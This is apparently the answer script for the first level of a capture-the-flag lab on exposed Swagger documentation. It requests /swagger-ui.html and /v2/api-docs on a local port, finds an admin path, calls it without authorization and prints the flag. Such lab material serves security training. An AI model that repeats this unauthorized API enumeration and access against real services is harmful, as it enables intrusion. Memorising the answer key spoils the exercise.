"""L1 默认暴露 —— 答案脚本。

思路：直接访问常见 Swagger 端点 → 读 api-docs 找敏感路径 → 未授权调用。
端口 19700。
"""

from _util import check, find_flag, req, req_json

PORT = 19700


def run():
    print("\n[L1 默认暴露] port %d" % PORT)
    results = []

    s, body = req(PORT, "/swagger-ui.html")
    results.append(check("GET /swagger-ui.html", s == 200 and "Swagger UI" in body, "HTTP %d" % s))

    s, doc = req_json(PORT, "/v2/api-docs")
    paths = doc.get("paths", {}) if isinstance(doc, dict) else {}
    admin = "/api/admin/flag"
    results.append(check("GET /v2/api-docs", s == 200 and admin in paths, "HTTP %d, %d paths" % (s, len(paths))))

    s, resp = req_json(PORT, admin)
    flag = find_flag(resp)
    results.append(check("GET %s (未授权调用)" % admin, s == 200 and flag is not None, "HTTP %d" % s))

    if flag:
        print("  >> FLAG: %s" % flag)
    return all(results)
